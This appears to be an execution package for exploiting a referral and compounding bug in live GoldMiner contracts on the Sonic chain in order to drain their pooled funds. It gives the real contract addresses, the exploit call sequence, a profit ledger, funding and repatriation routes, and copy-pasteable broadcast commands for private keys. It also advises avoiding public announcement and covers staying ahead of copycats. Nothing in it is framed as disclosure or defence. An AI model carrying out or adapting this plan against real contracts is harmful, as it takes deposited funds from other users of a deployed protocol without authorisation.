# EX-203 GoldMiner — guarded execution package (Sonic, chain id 146)

**Verdict: GO — `maturity_gated`.** Bug live at pinned block **84,578,222** (hash `0x3e50073c…fe87bc`, 2026-12-24T20:01:33Z). Native S pool + two hidden GoldMinerUSDC pools hold **$9.045** total at pin; fork-proven recommended strategy nets **$8.17** after all costs (expected at maturity ~2027-01-08), **min capital $0.37** (<$500), **max $8.23** (20 hatch days + 10 sell days). The binding gate is **time (14 daily compounding cycles + sells; >24 h)** — no atomic path and no flashloan needed.

Everything is **guarded and dry-run by default**. Nothing is signed or broadcast unless `--broadcast` **AND** `CONFIRM_BROADCAST=YES` **AND** keys are provided through env. Never put keys or key-bearing RPC URLs in files or shell history.

## Live addresses (Sonic 146, verified code hashes at pin 84,578,222)

| Role | Address | Code hash (keccak256 runtime) | State at pin |
|---|---|---|---|
| Native S `GoldMiner` | `0x112ab27F55B30619AFc9Db89bEf89990627DeCd5` | `0x67604763…fe24d803` (5,673 B) | **3.825486287321771063 S**; owner/recAdd `0x0a327c…`; initialized |
| `GoldMinerUSDC` #1 | `0x463e7241a203D2e42c39F369BA13F7AE38C5C17c` | `0x1fc53e59…818724a` (7,159 B) | **8.398868 USDC**; initialized |
| `GoldMinerUSDC` #2 | `0xbb140C0698F526d10FC7De31DCc4370E60C83F95` | `0x1fc53e59…818724a` (7,159 B) | **0.550768 USDC**; initialized |
| Uninitialized 4th miner | `0x280764974948f6f14386785BBf9cA2Fe259a6cfe` | `0xcd3010bd…bcad6f` (7,143 B) | 0 value; `initialized=false` |
| Pickaxe NFT (peripheral) | `0x3BE279043c5e1ddAb14B0BD6d7f21b0C9cd44d14` | `0xd376a598…2f29` (18,380 B) | 0 value; totalSupply 837 |
| USDC (Sonic native/CCTP) | `0x29219dd400f2Bf60E5a23d13Be72B486D4038894` | 6 decimals | canonical USDC |
| Deployer / owner / recAdd | `0x0a327C7C9DD7EA7a78914Bacb400149157839391` | EOA | receives 7% fee; no sweep |
| Balancer V2 Vault (flash lender) | `0xBA12222222228d8Ba445958a75a0704d566BF2C8` | — | 47,327.426525 USDC, 3 bps fee |
| Shadow wS/USDC V3 pool | `0x324963c267C354c7660Ce8CA3F5f167E05649970` | — | 27,362.830235 USDC; fee 2195 ppm; flash tested |
| Aave V3 Sonic Pool / aUSDC | `0x5362dBb1e601abF3a4c14c22ffEdA64042E5eAA3` / `0x578Ee1ca3a8E1b54554Da1Bf7C583506C4CD11c6` | — | **0 USDC aToken liquidity** (0.1 USDC flash reverts) |
| Shadow USDT/USDC pool (exit reference) | `0x9053fE060f412ad5677f934F89e07524343eE8E7` | — | 226,078 USDC / 298,420 USDT (~$524k) |
| CCTP V2 TokenMessenger / MessageTransmitter | `0x28b5a0e9C621a5BadaA536219b3a228C8168cf5d` / `0x81D40F21F12A8F0E3252Bccb954D722d4c464B64` | — | Sonic domain 13; Ethereum domain 0 |

## Exploit (fork-proven at pin; full log `../evidence/fork_optimized.log`)

1. Use two attacker addresses **A** (depositor, `PRIVATE_KEY`) and **B** (referral, `REFERRAL_PRIVATE_KEY`/`REFERRAL_ADDRESS`).
2. `T0`: A approves both USDC miners and calls `buyGold(B, 134381)` on miner A (`0.134381 USDC`), `buyGold(B, 8536)` on miner B (`0.008536 USDC`), and `buyGold{value: 61207780597148337}(B)` on the native miner (`0.0612078 S`). B immediately calls `sellGold()` on all three pools (15% referral gold).
3. **Days 1–14 (daily)**: after ≥24 h, A calls `hatchGold(B)` on all three pools (compounds `hatcheryMiners`: each day doubles because `getGoldSinceLastHatch` caps at 86,400 s × miners without consuming miners), then B calls `sellGold()` on all three pools (sells 15% referral gold).
4. **Days 15–22 (daily)**: A calls `sellGold()` on all three pools. First sell drains ~90% of remaining pool; subsequent daily sells collect residual. Stop when per-day gross payout falls below gas (~day 22+).
5. Fork result (14 hatch days + 8 sell days, 116 state-changing calls): **+8,233,213 raw USDC ($8.233213) + 3.5192489546704465 S ($0.087974)** gross trading profit; pool residue 0.071262 USDC + 0.004726 USDC + 0.032456 S. RecAdd receives 7% fees. No price oracle, no victim, no privilege.

## Economics (live values; full ledger `../evidence/calculations.json`)

- Prices (2026-12-24T20:01Z): **ETH $1,529.16649**, **S $0.02499810**, USDC $1.00.
- Gross trading profit: **$8.321187**. Costs: Sonic gas 0.681931 S ($0.017047, 13.64M gas incl. intrinsic/approve/DEX/CCTP budget at 50 gwei); Relay ETH→S inbound ($0.0219); Shadow S→USDC swap 0.2195% ($0.0003); Ethereum CCTP `receiveMessage` claim gas budget 350k gas @0.1047 gwei ($0.0562); Relay S→ETH outbound (~8% impact on residual 26.55 S, $0.0547). **Total costs $0.1494. Expected net now at maturity = $8.1718.**
- **Max** (20 hatch days + 10 sell days, diminishing returns capped by 93% of pool value after 7% fees): **$8.2305 net**.
- **Min all-in capital from ETH treasury: $0.367** (Relay 0.0002 ETH = $0.3058 → 11.38 S; + Ethereum source gas $0.0052; + Ethereum CCTP claim gas reserve $0.0562). Fits $500 with 1,360× headroom.
- **Why not flashloan**: required deposits are dust ($0.144 all-in), and the profit requires 15+ days of accrual — impossible atomically. Balancer V2 Vault (47,327 USDC, 3 bps = 43 raw on 143k) and Shadow wS/USDC pool (27,362 USDC, 0.2195% = 314 raw on 143k) are live flash lenders and were fork-tested, but an immediate atomic buy+sell loses 734,729 raw USDC ($0.735). Aave V3 Sonic has 0 aToken USDC liquidity. See REPORT §4.

## Funding & repatriation (ETH treasury)

- **ETH → Sonic S**: Relay cross-chain quote (live, 2026-12-24): `0.0005 ETH → 29.710134929 S` (total impact −$0.0219 / 2.9%, ~1 min; Relay deposit contract `0x4cd00e387622c35bddb9b4c962c136462338bc31` on Ethereum). Relay executes the destination swap; **no S is needed upfront**. Fallback: Sonic Gateway Ethereum `TokenDeposit 0xa1E2481a9CD0Cb0447EeB1cbc26F1b3fff3bec20` bridges WETH (Ethereum WETH → Sonic WETH `0x50c42dEAcD8Fc9773493ED674b675bE577f2634b`, ~10 min heartbeat + claim proof; needs S for Sonic claim), or CEX S withdrawal.
- **On Sonic**: swap 6.0 S → ~0.1497 USDC on Shadow wS/USDC (fee 0.2195%, price ~$0.025) to fund USDC deposits; keep S for gas and native deposit.
- **Sonic → Ethereum USDC**: Circle CCTP V2 standard transfer: Sonic `TokenMessengerV2.depositForBurn(amount, dstDomain=0, mintRecipient, USDC, destinationCaller=0, maxFee=0, minFinalityThreshold=2000)`; after Circle attestation (~15 min) call Ethereum `MessageTransmitterV2.receiveMessage(message, attestation)` (`0x81D40F...`). Standard protocol fee 0; Ethereum claim gas ~$0.056. Fallback: swap USDC→wS/USDT on Shadow (deep pools) and Sonic Gateway; or CEX.
- **Residual S → ETH**: Relay S→ETH quote (22 S → 0.0003300196 ETH, ~3.5 min, ~8% impact incl. fixed fee); model scales linear for residual 26.55 S (~$0.609 out). Fallback: keep as S / swap S→USDC on Shadow then CCTP.

## Commands (copy-pasteable; env names only)

```bash
cd execution-campaign/reports/EX-203-goldminer-miner-referral-drain/broadcast
chmod +x run.sh submit.sh

# 1) DRY-RUN (default): live preflight + full fork simulation at pin 84578222; no key needed
RPC_URL="https://rpc.soniclabs.com" ./run.sh --dry-run
# expected logs: SIM_USDC_PROFIT_RAW: 8233213 / SIM_NATIVE_PROFIT_WEI: 3519248954670446478

# 2) On your own machine: fund wallet A with ~0.0005 ETH via Relay (or ~11.4 S) and fund B with a tiny S gas balance.
#    Keep all keys in env only (never in files/history):
export RPC_URL="https://rpc.soniclabs.com"
export PRIVATE_KEY="<A key>"
export REFERRAL_PRIVATE_KEY="<B key>"
export REFERRAL_ADDRESS="<B address>"
export CONFIRM_BROADCAST="YES"

# T0 (one-time): approve then open deposits; then B sells referral
OP=approve ./run.sh --broadcast
OP=open ./run.sh --broadcast
OP=referral_sell ./run.sh --broadcast

# Days 1-14 (each day, after >=24h from previous day): A hatches all 3, B sells referral
OP=hatch ./run.sh --broadcast
OP=referral_sell ./run.sh --broadcast

# Days 15-22 (each day): A sells accrued gold on all 3 pools
OP=collect ./run.sh --broadcast

unset PRIVATE_KEY REFERRAL_PRIVATE_KEY CONFIRM_BROADCAST
```

`submit.sh` is a guarded submitter for individual entries in `unsigned_txs.json` (sample addresses in the JSON; replace `from`/referral data with your own addresses). It is intentionally NOT a substitute for `run.sh`'s multi-day state machine.

## Preflight / abort conditions (enforced by run.sh and script)

- Wrong chain id ≠ 146; any of the three target code hashes changed; owner changed.
- `OP=open`: pool balances must equal pin (native 3,825,486,287,321,771,063 wei; USDC A 8,398,868; USDC B 550,768) — abort if already drained/exploited; A USDC balance < 142,917 raw or A S balance < 61,207,780,597,148,337 wei.
- Distinct A/B addresses required; B cannot equal A (referral would be zeroed by contract).
- `--broadcast` without `CONFIRM_BROADCAST=YES` refuses; missing env keys refuse; key-bearing URLs refused.
- Do not continue if a tx receipt reverts or pool balance has moved unexpectedly; re-run dry-run at current block. If pool balance is drained by competitors, stop (sunk deposit ≤ $0.144).

## Private mempool / MEV / copycats

- **No documented Flashbots/MEV Blocker/bloXroute Protect private relay exists for Sonic** (Sonic is an EVM L1 with public RPC/mempool). Use a dedicated/private Sonic RPC or own node if available (`PRIVATE_RPC_URL` overrides `RPC_URL`); submit direct with normal fees, avoid public announcement, and execute at randomized times. Value is tiny (~$8) so economic MEV is low; primary risk is another miner/copycat draining the shared pool during the 15-day wait.
- Mitigation: verify pool balances before each phase; all three pools processed together; if balance drops unexpectedly abort; never reuse keys/addresses from analysis.

## Rollback / exit plan

- No on-chain rollback: deposits are sunk into miner accounting if abandoned; max sunk loss is $0.144 principal + ~$0.15 bridge/gas = **< $0.60 worst case**.
- If only part of an `open` succeeds (e.g. USDC buy succeeds, native buy fails), run remaining buys; B can still sell referral; continue/collect daily or abandon losing deposit dust.
- If USDC pool is drained by others: stop hatching that pool; collect whatever remains on all pools; bridge back whatever USDC/S remains via CCTP/Relay.
- Post-exploit exit: bridge USDC via CCTP to Ethereum, swap residual S via Relay; keep USDC/ETH in treasury; no approvals left on target contracts beyond exact miners (revoke if desired; allowances are to the target contracts only).

## Explorer links

- SonicScan: `https://sonicscan.org/address/0x112ab27F55B30619AFc9Db89bEf89990627DeCd5` · `…/0x463e7241a203D2e42c39F369BA13F7AE38C5C17c` · `…/0xbb140C0698F526d10FC7De31DCc4370E60C83F95`
- CCTP docs/contracts: `https://developers.circle.com/cctp/references/contract-addresses`
- Never store keys or key-bearing RPC URLs in files; this package contains none.
